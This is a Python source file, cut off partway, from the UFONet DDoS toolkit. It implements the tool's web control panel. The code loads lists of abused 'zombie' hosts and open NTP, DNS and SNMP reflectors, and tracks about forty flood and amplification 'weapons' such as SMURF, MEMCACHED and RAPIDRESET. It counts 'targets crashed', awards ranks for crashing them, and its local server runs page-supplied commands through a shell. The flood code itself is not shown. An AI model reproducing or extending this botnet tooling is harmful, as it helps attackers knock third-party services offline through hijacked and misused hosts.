#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
#######WORKAROUND PYTHON(3) VERSIONS####################
import platform                                       
python_version = "python"+platform.python_version_tuple()[0]+"."+platform.python_version_tuple()[1] 
#######################################################

import socket, threading, re, os, time, random
import webbrowser, subprocess, json, sys, requests, shlex
_AJAX_MAP_CACHE = None
import urllib.request, urllib.error, urllib.parse
from urllib.parse import urlparse as urlparse
from time import gmtime, strftime, strptime
from decimal import Decimal
from random import shuffle
from .options import UFONetOptions
from .main import UFONet
from core.tools.abductor import Abductor


check_ip_service1 = 'https://api.ipify.org'
check_ip_service2 = 'https://icanhazip.com'
check_ip_service3 = 'https://ifconfig.me/ip'

torrent_seed = "https://ufonet.03c8.net/ufonet/ufonet-v2.0.tar.gz.torrent" # current torrent seed [OK! 20/05/2026]

links_msg_sep = "#L#" # links stream separator
streams_msg_sep = "#S#" # streams stream separator
games_msg_sep = "#G#" # games stream separator
badkeys = [";", "/"] # some bad keys

host = "0.0.0.0"
port = 9999

class ClientThread(threading.Thread):
    def __init__(self, ip, port, socket):
        threading.Thread.__init__(self)
        self.ip = ip
        self.port = port
        self.socket = socket
        self.pages = Pages()

    def run(self):
        req = self.socket.recv(2048)
        res = self.pages.get(req)
        if res is None:
            self.socket.close()
            return
        out = "HTTP/1.0 %s\r\n" % res["code"]
        out += "Content-Type: %s\r\n" % res["ctype"]
        out += "Cache-Control: no-store, no-cache, must-revalidate, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\n\r\n"
        out += "%s" % res["html"]
        try:
            self.socket.send(out.encode('utf-8'))
        except Exception:

            self.socket.send(out)
        self.socket.close()
        if "run" in res and len(res["run"]):
            subprocess.Popen(res["run"], shell=True)

class Pages():
    def file_len(self, fn):
        with open(fn) as f:
            for i, l in enumerate(f):
                pass
        return i + 1

    def _demo_drone_js(self):
        import json as _json, io as _io, contextlib as _cl
        _shared = getattr(Pages, "_demo_js_shared", None)
        if _shared and _shared != "null":
            return _shared
        if getattr(self, "_demo_js_cache", None) is not None:
            return self._demo_js_cache
        js = "null"
        try:
            ip = None
            for _svc in (check_ip_service1, check_ip_service2, check_ip_service3):
                try:
                    _t = requests.get(_svc, timeout=2).text.strip()
                    if re.match(r'^\d+\.\d+\.\d+\.\d+$', _t):
                        ip = _t; break
                except Exception:
                    continue
            if ip:
                from .ajaxmap import AjaxMap
                _buf = _io.StringIO()
                with _cl.redirect_stdout(_buf), _cl.redirect_stderr(_buf):
                    geo = AjaxMap().geo_ip("http://" + ip)
                if geo:
                    lat = geo.get("latitude"); lon = geo.get("longitude")
                    if lat not in (None, "-", "") and lon not in (None, "-", ""):
                        js = _json.dumps([[float(lat), float(lon)],
                            geo.get("city") or "-", geo.get("country") or geo.get("country_code") or "-",
                            geo.get("country_code") or "--", geo.get("asn") or "-",
                            ip, geo.get("host_name") or ip])
        except Exception:
            js = "null"
        self._demo_js_cache = js
        if js != "null":
            Pages._demo_js_shared = js
        return js

    def _stats_panel(self):
        weps = [("LOIC","aloic"),("LORIS","aloris"),("UFOSYN","aufosyn"),("SPRAY","aspray"),("SMURF","asmurf"),("XMAS","axmas"),("NUKE","anuke"),("TACHYON","atachyon"),("MONLIST","amonlist"),("FRAGGLE","afraggle"),("SNIPER","asniper"),("UFOACK","aufoack"),("UFORST","auforst"),("DROPER","adroper"),("OVERLAP","aoverlap"),("PINGER","apinger"),("UFOUDP","aufoudp"),("MEMCACHED","amemcached"),("CHARGEN","achargen"),("CLDAP","acldap"),("SSDP","assdp"),("QOTD","aqotd"),("TFTP","atftp"),("WSDISCO","awsdisco"),("COAP","acoap"),("MSSQL","amssql"),("ARMS","aarms"),("PLEX","aplex"),("NETBIOS","anetbios"),("RIPV1","aripv1"),("MIDDLEBOX","amiddlebox"),("RAPIDRESET","arapidreset"),("SLOWREAD","aslowread"),("GOLDENEYE","agoldeneye"),("FINFLOOD","afinflood"),("SACKPANIC","asackpanic"),("GETBULK","agetbulk"),("RUDY","arudy"),("PIPELINE","apipeline")]
        tea = 0
        for _, a in weps:
            try:
                tea += int(getattr(self, a, 0))
            except Exception:
                pass
        stats = [("Total Cargo", self.total_botnet), ("Scanner (harvesting)", self.ascanner), ("CWEs (dorked)", getattr(self, "cwe_total", 0)), ("Max. Chargo", self.amax_chargo), ("Created (launched)", self.amissions), ("Attacks (completed)", self.acompleted), ("Targets (crashed)", self.tcrashed), ("Crashing", str(round(self.mothership_acc, 2)) + "%"), ("Flying (times)", self.aflying)]
        out = "<div class='panel clip statside'><div class='shiphd'>⊞ MOTHERSHIP · " + str(self.mothership_id).strip() + "</div><div class='statrows'>"
        for k, v in stats:
            out += "<div><span>" + k + "</span><b>" + str(v) + "</b></div>"
        out += "</div><div class='statwphd'>EXTRA WEAPONS <span class='dim'>(used)</span> · <b>" + str(tea) + "</b></div><div class='statwp'>"
        for k, a in weps:
            out += "<div><span>" + k + "</span><b>" + str(getattr(self, a, 0)) + "</b></div>"
        out += "</div></div>"
        return out

    def html_army_map(self,target=None):
        from core.gui import render
        try:
            swarm = int(self.file_len(self.zombies_file))+int(self.file_len(self.aliens_file))+int(self.file_len(self.droids_file))+int(self.file_len(self.ucavs_file))+int(self.file_len(self.rpcs_file))+int(self.file_len(self.ntps_file))+int(self.file_len(self.dnss_file))+int(self.file_len(self.snmps_file))
            try:
                import glob as _glob
                cwe_files = _glob.glob('botnet/cwe-*.txt')
                for _cf in cwe_files:
                    swarm += int(self.file_len(_cf))
            except Exception:
                pass
        except Exception:

            swarm = 0
        target_js = ""
        if target is not None:
            target_js = "doll = new Doll('"+target+"'); $('#ufomsg').load('/js/ajax.js?fetchdoll="+target+"');"
        crypto_key = getattr(self, "crypto_key", "") or ""
        try:
            with open(getattr(self, "misc_file", "core/txt/misc.txt")) as _mf:
                _mottos = [l.strip() for l in _mf if l.strip() and not l.strip().lower().startswith("donate") and "faq:" not in l.lower()]
        except Exception:
            _mottos = []
        mottos_js = json.dumps(_mottos)
        return render("templates/deck.html", SWARM=swarm, RANK=self.ranking, LOGO=self.ufonet_logo_img, ALIEN=self.alien7_img, A_EXPLORE=self.alien3_img, A_ATTACK=self.alien8_img, A_HELP=self.aliens_img, MOTTOS_JS=mottos_js, DEMO_JS=self._demo_drone_js(), STATS_PANEL=self._stats_panel(), CACHE_BUST=str(int(time.time())))

    def __init__(self):
        self.agents_file = 'core/txt/user-agents.txt' # set source path to retrieve user-agents
        self.zombies_file = "botnet/zombies.txt" # set source path to retrieve 'zombies'
        self.aliens_file = "botnet/aliens.txt" # set source path to retrieve 'aliens'
        self.droids_file = "botnet/droids.txt" # set source path to retrieve 'droids'
        self.ucavs_file = "botnet/ucavs.txt" # set source path to retrieve 'ucavs'
        self.rpcs_file = "botnet/rpcs.txt" # set source path to retrieve 'rpcs'
        self.ntps_file = "botnet/ntp.txt" # set source path to retrieve 'ntps'
        self.dnss_file = "botnet/dns.txt" # set source path to retrieve 'dns'
        self.snmps_file = "botnet/snmp.txt" # set source path to retrieve 'snmps'
        self.release_date_file = "docs/release.date" # set source path to retrieve release date
        self.mothership_webcfg_file = 'core/json/webcfg.json' # set source for mothership webcfg
        self.mothership_stats_file = 'core/json/stats.json' # set source for mothership stats
        self.mothership_boardcfg_file = 'core/json/boardcfg.json' # set source for mothership boardcfg
        self.mothership_gridcfg_file = 'core/json/gridcfg.json' # set source for mothership gridcfg
        self.mothership_supplycfg_file = 'core/json/supplycfg.json' # set source for mothership supplyscfg
        self.mothership_model_file = 'core/txt/model.txt' # set source for mothership model
        f = open(self.mothership_model_file) # extract mothership model
        self.mothership_model = f.read()
        f.close()
        self.ranking = "Rookie Star" # set starting rank
        self.referer = 'http://127.0.0.1/'
        # read requests configuration file (json)
        try:
            with open(self.mothership_webcfg_file) as data_file:    
                data = json.load(data_file)
        except Exception:

            if os.path.exists(self.mothership_webcfg_file) == True:
                print('[Error] [AI] Cannot open: "core/json/webcfg.json" -> [Aborting!]\n')
                return
            else: # generate default requests configuration file
                print('[Info] [AI] Cannot found: "core/json/webcfg.json" -> [Generating!]')
                with open(self.mothership_webcfg_file, "w") as f:
                    json.dump({"rproxy": "NONE", "ruseragent": "RANDOM", "rreferer": "RANDOM", "rhost": "NONE", "rxforw": "on", "rxclient": "on", "rtimeout": "10", "rretries": "1", "rdelay": "0", "threads": "5", "rssl": "off"}, f, indent=4)
        # set values of requests configuration from json file to html form
        with open(self.mothership_webcfg_file) as data_file:
            data = json.load(data_file)
        self.agents = [] # generating available user-agents
        f = open(self.agents_file)
        agents = f.readlines()
        f.close()
        for agent in agents:
            self.agents.append(agent)
        self.user_agent = random.choice(self.agents).strip()
        self.rproxy = data["rproxy"]
        if self.rproxy == "NONE":
            self.rproxy = ""
        self.ruseragent = data["ruseragent"]
        if self.ruseragent == "RANDOM":
            self.ruseragent = self.user_agent # random user-agent
        self.rreferer = data["rreferer"]
        if self.rreferer == "RANDOM":
            self.rreferer = self.referer # random referer
        self.rhost = data["rhost"]
        if self.rhost == "NONE":
            self.rhost = ""
        self.rxforw = data["rxforw"]
        if self.rxforw == "on":
            self.rxforw_check = 'checked'
        else:
            self.rxforw_check = ''
        self.rxclient = data["rxclient"]
        if self.rxclient == "on":
            self.rxclient_check = 'checked'
        else:
            self.rxclient_check = ''
        self.rtimeout = data["rtimeout"]
        self.rretries = data["rretries"]
        self.rdelay = data["rdelay"]
        self.threads = data["threads"]
        self.rssl = data["rssl"]
        if self.rssl == "on":
            self.rssl_check = 'checked'
        else:
            self.rssl_check = ''
        self.mothershipname = "core/txt/shipname.txt"
        self.ufonet_logo_img = open("core/images/ufonet-logo.txt").read()
        self.aliens_img = open("core/images/aliens.txt").read()
        self.alien1_img = open("core/images/aliens/alien1.txt").read()
        self.alien2_img = open("core/images/aliens/alien2.txt").read()
        self.alien3_img = open("core/images/aliens/alien3.txt").read()
        self.alien4_img = open("core/images/aliens/alien4.txt").read()
        self.alien5_img = open("core/images/aliens/alien5.txt").read()
        self.alien6_img = open("core/images/aliens/alien6.txt").read()
        self.alien7_img = open("core/images/aliens/alien7.txt").read()
        self.alien8_img = open("core/images/aliens/alien8.txt").read()
        self.alien9_img = open("core/images/aliens/alien9.txt").read()
        self.alien10_img = open("core/images/aliens/alien10.txt").read()
        self.alien11_img = open("core/images/aliens/alien11.txt").read()
        self.alien12_img = open("core/images/aliens/alien12.txt").read()
        self.alien13_img = open("core/images/aliens/alien13.txt").read()
        self.ranking_grid_total = 0
        self.ranking_grid_rookie = 0
        self.ranking_grid_mercenary = 0
        self.ranking_grid_bandit = 0
        self.ranking_grid_ufommander = 0
        self.ranking_grid_ufoleet = 0
        self.ranking_grid_unknown = 0
        self.ranking_top5_player1 = "Anonymous"
        self.ranking_top5_player2 = "Anonymous"
        self.ranking_top5_player3 = "Anonymous"
        self.ranking_top5_player4 = "Anonymous"
        self.ranking_top5_player5 = "Anonymous"
        self.ranking_similar_player1 = "Anonymous"
        self.ranking_similar_player2 = "Anonymous"
        self.ranking_similar_player3 = "Anonymous"
        self.ranking_top1_player1 = "Anonymous"
        f = open(self.mothershipname) # extract ship name
        self.mothership_id = f.read()
        self.mothership_id = self.mothership_id[:25] # truncating anti-formats ;-)
        f.close()
        f = open(self.release_date_file) # extract release creation datetime
        self.release_date = f.read()
        f.close()
        data = None
        for _ in range(10):
            try:
                with open(self.mothership_stats_file, "r") as stats_json_file:
                    data = json.load(stats_json_file)
                break
            except (ValueError, OSError):
                time.sleep(0.03)
        if not isinstance(data, dict):
            data = {}
        for _k in ("flying", "scanner", "transferred", "max_chargo", "missions", "completed", "crashed", "loic", "loris", "ufosyn", "spray", "smurf", "fraggle", "xmas", "nuke", "ufoack", "uforst", "droper", "overlap", "pinger", "ufoudp", "tachyon", "monlist", "sniper", "threads", "rhost", "rproxy", "rreferer", "ruseragent", "rtimeout", "rretries", "rdelay", "rssl", "rxforw", "rxclient"):
            data.setdefault(_k, "0")
        self.abductor = Abductor(self) # call abductor for data size conversor
        self.aflying = data["flying"]
        self.ascanner = data["scanner"]
        try:
            import glob as _g
            self.cwe_total = sum(self.file_len(f) for f in _g.glob('botnet/cwe-*.txt'))
        except Exception:
            self.cwe_total = 0
        self.atransferred = data["transferred"]
        self.amax_chargo = data["max_chargo"]
        self.amissions = data["missions"]
        self.acompleted = data["completed"]
        self.aloic = data["loic"]
        self.aloris = data["loris"]
        self.aufosyn = data["ufosyn"]
        self.aspray = data["spray"]
        self.asmurf = data["smurf"]
        self.axmas = data["xmas"]
        self.anuke = data["nuke"]
        self.atachyon = data["tachyon"]
        self.amonlist = data["monlist"]
        self.afraggle = data["fraggle"]
        self.asniper = data["sniper"]
        self.aufoack = data["ufoack"]
        self.auforst = data["uforst"]
        self.adroper = data["droper"]
        self.aoverlap = data["overlap"]
        self.apinger = data["pinger"]
        self.aufoudp = data["ufoudp"]
        self.amemcached = data.get("memcached", 0)
        self.achargen = data.get("chargen", 0)
        self.acldap = data.get("cldap", 0)
        self.assdp = data.get("ssdp", 0)
        self.aqotd = data.get("qotd", 0)
        self.atftp = data.get("tftp", 0)
        self.awsdisco = data.get("wsdisco", 0)
        self.acoap = data.get("coap", 0)
        self.amssql = data.get("mssql", 0)
        self.aarms = data.get("arms", 0)
        self.aplex = data.get("plex", 0)
        self.anetbios = data.get("netbios", 0)
        self.aripv1 = data.get("ripv1", 0)
        self.amiddlebox = data.get("middlebox", 0)
        self.arapidreset = data.get("rapidreset", 0)
        self.aslowread = data.get("slowread", 0)
        self.agoldeneye = data.get("goldeneye", 0)
        self.afinflood = data.get("finflood", 0)
        self.asackpanic = data.get("sackpanic", 0)
        self.agetbulk = data.get("getbulk", 0)
        self.arudy = data.get("rudy", 0)
        self.apipeline = data.get("pipeline", 0)
        self.tcrashed = data["crashed"]
        if int(self.acompleted) > 0: # check for attacks completed
            self.mothership_acc = Decimal((int(self.tcrashed) * 100) / int(self.acompleted)) # decimal rate: crashed*100/completed
        else:
            self.mothership_acc = 100 # WarGames: "the only way to win in Nuclear War is not to play"
        if int(self.acompleted) < 5: # generating motherships commander ranks by rpg/experiences
            self.ranking = "Rookie"
        elif int(self.acompleted) > 4 and int(self.tcrashed) < 1: # add first ranking step on 5 complete attacks
            self.ranking = "Mercenary"
        elif int(self.tcrashed) > 0 and int(self.tcrashed) < 2: # second ranking step with almost 1 crashed
            self.ranking = "Bandit"
        elif int (self.acompleted) < 50 and int(self.tcrashed) > 4: # third ranking value is only for real "crashers" ;-)
            self.ranking = "UFOmmander!"
        elif int(self.acompleted) > 49 and int(self.tcrashed) > 4: # this people is trying to build a Global Federated Network >-)
            self.ranking = "UFOl33t!"
        f = open(self.zombies_file)
        self.zombies = f.readlines()
        self.zombies = [zombie.replace('\n', '') for zombie in self.zombies]
        self.list_zombies = []
        for zombie in self.zombies:
            t = urlparse(zombie)
            name_zombie = t.netloc
            if "www." in name_zombie:
                name_zombie = name_zombie.replace("www.","")
            self.list_zombies.append(name_zombie)
        self.num_zombies = str(len(self.zombies))
        f.close()
        f = open(self.aliens_file)
        self.aliens = f.readlines()
        self.aliens = [alien.replace('\n', '') for alien in self.aliens]
        self.list_aliens = []
        for alien in self.aliens:
            t = urlparse(alien)
            name_alien = t.netloc
            if "www." in name_alien:
                name_alien = name_alien.replace("www.","")
            self.list_aliens.append(name_alien)
        self.num_aliens = str(len(self.aliens))
        f.close()
        f = open(self.droids_file)
        self.droids = f.readlines()
        self.droids = [droid.replace('\n', '') for droid in self.droids]
        self.list_droids = []
        for droid in self.droids:
            t = urlparse(droid)
            name_droid = t.netloc
            if "www." in name_droid:
                name_droid = name_droid.replace("www.","")
            self.list_droids.append(name_droid)
        self.num_droids = str(len(self.droids))
        f.close()
        f = open(self.ucavs_file)
        self.ucavs = f.readlines()
        self.ucavs = [ucav.replace('\n', '') for ucav in self.ucavs]
        self.list_ucavs = []
        for ucav in self.ucavs:
            t = urlparse(ucav)
            name_ucav = t.netloc
            if "www." in name_ucav:
                name_ucav = name_ucav.replace("www.","")
            self.list_ucavs.append(name_ucav)
        self.num_ucavs = str(len(self.ucavs))
        f.close()
        f = open(self.rpcs_file)
        self.rpcs = f.readlines()
        self.rpcs = [rpc.replace('\n', '') for rpc in self.rpcs]
        self.list_rpcs = []
        for rpc in self.rpcs:
            t = urlparse(rpc)
            name_rpc = t.netloc
            if "www." in name_rpc:
                name_rpc = name_rpc.replace("www.","")
            self.list_rpcs.append(name_rpc)
        self.num_rpcs = str(len(self.rpcs))
        f.close()
        f = open(self.ntps_file)
        self.ntps = f.readlines()
        self.ntps = [ntp.replace('\n', '') for ntp in self.ntps]
        self.list_ntps = []
        for ntp in self.ntps:
            t = urlparse(ntp)
            name_ntp = t.netloc
            if "www." in name_ntp:
                name_ntp = name_ntp.replace("www.","")
            self.list_ntps.append(name_ntp)
        self.num_ntps = str(len(self.ntps))
        f.close()
        f = open(self.dnss_file)
        self.dnss = f.readlines()
        self.dnss = [dns.replace('\n', '') for dns in self.dnss]
        self.list_dnss = []
        for dns in self.dnss:
            t = urlparse(dns)
            name_dns = t.netloc
            if "www." in name_dns:
                name_dns = name_dns.replace("www.","")
            self.list_dnss.append(name_dns)
        self.num_dnss = str(len(self.dnss))
        f.close()
        f = open(self.snmps_file)
        self.snmps = f.readlines()
        self.snmps = [snmp.replace('\n', '') for snmp in self.snmps]
        self.list_snmps = []
        for snmp in self.snmps:
            t = urlparse(snmp)
            name_snmp = t.netloc
            if "www." in name_snmp:
                name_snmp = name_snmp.replace("www.","")
            self.list_snmps.append(name_snmp)
        self.num_snmps = str(len(self.snmps))
        f.close()
        self.list_zombies = [n or self.zombies[i].strip() for i, n in enumerate(self.list_zombies)]
        self.list_aliens = [n or self.aliens[i].strip() for i, n in enumerate(self.list_aliens)]
        self.list_droids = [n or self.droids[i].strip() for i, n in enumerate(self.list_droids)]
        self.list_ucavs = [n or self.ucavs[i].strip() for i, n in enumerate(self.list_ucavs)]
        self.list_rpcs = [n or self.rpcs[i].strip() for i, n in enumerate(self.list_rpcs)]
        self.list_ntps = [n or self.ntps[i].strip() for i, n in enumerate(self.list_ntps)]
        self.list_dnss = [n or self.dnss[i].strip() for i, n in enumerate(self.list_dnss)]
        self.list_snmps = [n or self.snmps[i].strip() for i, n in enumerate(self.list_snmps)]
        def _wrap(value):
            v = value.strip()
            if not v:
                return v
            href = v if v.startswith(('http://', 'https://')) else 'http://' + v
            return '<a href="' + href + '" target="_blank">' + v + '</a>'
        self.zombies = [_wrap(x) for x in self.zombies]
        self.aliens = [_wrap(x) for x in self.aliens]
        self.droids = [_wrap(x) for x in self.droids]
        self.ucavs = [_wrap(x) for x in self.ucavs]
        self.rpcs = [_wrap(x) for x in self.rpcs]
        self.ntps = [_wrap(x) for x in self.ntps]
        self.dnss = [_wrap(x) for x in self.dnss]
        self.snmps = [_wrap(x) for x in self.snmps]
        self.total_botnet = str(int(self.num_zombies) + int(self.num_aliens) + int(self.num_droids) + int(self.num_ucavs) + int(self.num_rpcs) + int(self.num_ntps) + int(self.num_dnss) + int(self.num_snmps))
        self.current_tasks = ''
        self.options = UFONetOptions()
        self.pages = {}
        self.pages["/header"] = """<!DOCTYPE html><html>
<head>
<link rel="icon" type="image/x-icon" href="data:image/x-icon;base64,AAABAAMAEBAAAAEAIABoBAAANgAAACAgAAABACAAKBEAAJ4EAAAwMAAAAQAgAGgmAADGFQAAKAAAABAAAAAgAAAAAQAgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADYAAAAMAAAAcQAAAK4AAADAAAAAuwAAAIAAAAADAAAAgAAAAN4AAADSAAAApQAAAMEAAAD0AAAAnQAAAA4AAADvAAAA+gAAAPQAAACvAAAAkwAAAKMAAADuAAAAnwAAAPoAAACEAAAAtAAAANAAAACOAAAAZQAAAN4AAACxAAAAKgAAAHgAAABZAAAALgAAAGQAAAB/AAAAnAAAAP4AAADRAAAA4AAAAP8AAAD+AAAA4AAAADUAAABBAAAA9gAAABYAAADjAAAA/wAAAP8AAAD4AAAA7AAAAPYAAAD/AAAA/gAAALkAAAAjAAAAMAAAALYAAAC/AAAAFQAAAGcAAABMAAAA8gAAACUAAAAkAAAADwAAAEQAAAD+AAAA/wAAAP8AAABFAAAAAAAAAAAAAABaAAAA3gAAAAAAAAAAAAAAMQAAAPIAAAABAAAAAAAAAF8AAADyAAAA/wAAAP8AAAD/AAAA+AAAAHQAAAAAAAAAgwAAALcAAAAAAAAAAAAAABwAAAD+AAAAEgAAAFEAAADnAAAA/wAAAP8AAAD/AAAA/wAAAP8AAADoAAAAbAAAAMgAAABwAAAAAAAAAAAAAAB8AAAA4QAAAAsAAAC3AAAA4gAAAPQAAABtAAAAdQAAAGQAAADvAAAA8AAAALYAAAD5AAAASAAAAAAAAAAAAAAAXAAAACoAAABQAAAAhgAAAP4AAABeAAAAZAAAAB8AAABlAAAARwAAAP4AAACFAAAA/wAAAN8AAACzAAAARgAAAAAAAAAAAAAAgQAAAFoAAAD/AAAA2gAAAEAAAAB7AAAALwAAAMIAAAD/AAAAWwAAALQAAAB7AAAAmgAAACwAAAAAAAAAAAAAAIoAAAAsAAAA+wAAAP8AAAD4AAAAyAAAAPAAAAD/AAAA/gAAACsAAACjAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABrAAAAPwAAAKkAAAD/AAAA/wAAAP8AAAD/AAAA/wAAAMQAAAAkAAAAhwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAJAAAAJIAAAAXAAAA1gAAAP8AAAD/AAAA/wAAAOQAAAAlAAAAeQAAAD0AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACcAAAAMgAAAAsAAABrAAAAmAAAAHQAAAASAAAAIQAAAK0AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADwAAALUAAABMAAAAAAAAAAAAAAAAAAAAPQAAALoAAAAaAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAJAAAAfgAAALoAAAC1AAAAuQAAAIsAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAKAAAACAAAABAAAAAAQAgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAGgAAAFAAAABtAAAAfQAAAIUAAACBAAAAbgAAAD0AAAADAAAAAAAAAAAAAAACAAAAXQAAALAAAADKAAAAugAAAJEAAABfAAAAOgAAAFoAAACuAAAA8QAAAOQAAACEAAAAEQAAAAAAAAAAAAAAcwAAAGYAAAAIAAAAKwAAAK8AAAD8AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/gAAAMIAAAAMAAAAAQAAAKQAAAD+AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAADjAAAAOAAAAAAAAAD4AAAA/wAAAPEAAAD8AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAHsAAABaAAAA/gAAAP8AAAD2AAAA2gAAAPQAAAD+AAAA/wAAAP8AAAD/AAAA6AAAAK4AAADhAAAA/wAAAP8AAADwAAAAKAAAAMcAAAD/AAAA/wAAAP8AAAD+AAAA1QAAAH0AAABEAAAAKgAAACcAAAA5AAAAVQAAALwAAAD/AAAA4AAAAMkAAAD/AAAA7wAAACkAAAAXAAAAVAAAAIsAAACrAAAAmAAAAE0AAAAHAAAAAAAAAAgAAACAAAAA+wAAAP8AAACwAAAAEwAAAJUAAADbAAAAygAAAFoAAAACAAAAAAAAAAAAAAAAAAAADwAAACcAAAADAAAAPgAAAP8AAAD+AAAA/gAAAP8AAACJAAAAiwAAAPgAAAD/AAAA/wAAAP8AAAD+AAAA7wAAAJMAAAAOAAAAAAAAAAAAAACRAAAA/wAAAPUAAAAAAAAAAAAAAAAAAAA+AAAAhAAAAIQAAABjAAAAVQAAAJEAAADzAAAA/wAAANQAAAA5AAAA+gAAAP8AAAD/AAAA/gAAAL8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAMMAAAAEAAAAAAAAAHYAAAD/AAAA6AAAAAAAAAABAAAAkwAAAP4AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAOgAAAD1AAAA/wAAAP8AAAD+AAAA/QAAAP8AAADVAAAAVgAAADYAAABIAAAAeAAAANoAAAD/AAAA/wAAAFsAAAAAAAAAUgAAAP4AAABqAAAAAAAAAFcAAAD+AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA5AAAALUAAAD+AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA8gAAACEAAAAAAAAAAAAAAAAAAAAAAAAAFAAAAOsAAAD/AAAApgAAAAAAAAADAAAANwAAAAAAAAAAAAAAmQAAAP8AAAD7AAAAZgAAADEAAABCAAAAUQAAADgAAAAGAAAAAAAAAKgAAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAACJAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAsQAAAP8AAADCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACXAAAA/wAAAM8AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADAAAAaAAAAP4AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAIEAAAALAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAC4AAAA/wAAALoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAHcAAAD/AAAA1wAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAMQAAAMwAAAD+AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAOMAAABSAAAAAAAAAAAAAAAAAAAAAgAAAOUAAAD/AAAAkgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAATwAAAP8AAADzAAAABAAAAAAAAAAAAAAAAAAAAFUAAAD2AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP0AAACBAAAAAAAAAAAAAAAqAAAA/gAAAP8AAABNAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAyAAAA/wAAAP4AAAAdAAAAAAAAAAAAAABFAAAA+QAAAPEAAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA8wAAAPwAAAB5AAAAAAAAAG8AAAD/AAAA9gAAAA0AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAD4AAAD/AAAA/wAAACwAAAAAAAAAGgAAAOgAAADDAAAA8AAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD9AAAAtwAAAPsAAAA+AAAAswAAAP8AAAC9AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAuAAAAP8AAAD2AAAADQAAAAAAAACgAAAA4AAAAJ4AAAD/AAAA/wAAAP8AAADvAAAAdAAAACYAAAAoAAAAawAAAOQAAAD/AAAA/wAAAP8AAADGAAAAtwAAANMAAADpAAAA/wAAAI4AAAAAAAAAAAAAAAAAAAAAAAAAAAAAADwAAAD+AAAA/wAAAJIAAAAAAAAAIQAAAPoAAABjAAAA7AAAAP8AAAD/AAAA1AAAACIAAAAwAAAAxAAAAMMAAAAvAAAAFQAAAMEAAAD/AAAA/wAAAP4AAABVAAAA+wAAAP8AAAD/AAAAkgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAbwAAAPcAAACjAAAABwAAAAAAAAB8AAAA5QAAAD0AAAD+AAAA/wAAANUAAAAXAAAAAAAAAMIAAAAvAAAANAAAAMMAAAAAAAAADAAAAMUAAAD/AAAA/wAAAG0AAAC0AAAA/wAAAP8AAADzAAAAjQAAAGUAAABpAAAAIAAAAAAAAAACAAAACQAAAAAAAAAAAAAAAAAAAMQAAACYAAAAXgAAAP8AAAD/AAAAjwAAAAAAAAAAAAAA0AAAAAwAAAAPAAAA0gAAAAAAAAAAAAAATAAAAP4AAAD/AAAAlQAAAGEAAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAADsAAAADgAAAAAAAAAAAAAAAAAAAAAAAAADAAAA8gAAAF8AAABsAAAA/wAAAP8AAAD+AAAAbgAAAAAAAABsAAAA0wAAANUAAABqAAAAAAAAADIAAADrAAAA/wAAAP8AAACjAAAAKAAAAP4AAACQAAAA1QAAAP0AAAD/AAAA/wAAAK4AAAACAAAAAAAAAAAAAAAAAAAAAAAAABUAAAD9AAAAPQAAAGAAAAD/AAAA/wAAAP8AAAD9AAAAjAAAAAkAAAAjAAAAIgAAAAAAAABVAAAA7wAAAP8AAAD/AAAA/wAAAJcAAAAKAAAA+wAAAEkAAAABAAAAGwAAADcAAAA1AAAAAwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAHAAAAP4AAAAyAAAAOgAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA5AAAAJkAAACKAAAAxAAAAP4AAAD/AAAA/wAAAP8AAAD/AAAAcQAAAAMAAAD4AAAAUgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAATAAAA/QAAAD4AAAAIAAAA7wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP8AAAD/AAAA/wAAAP4AAAAwAAAACwAAAPsAA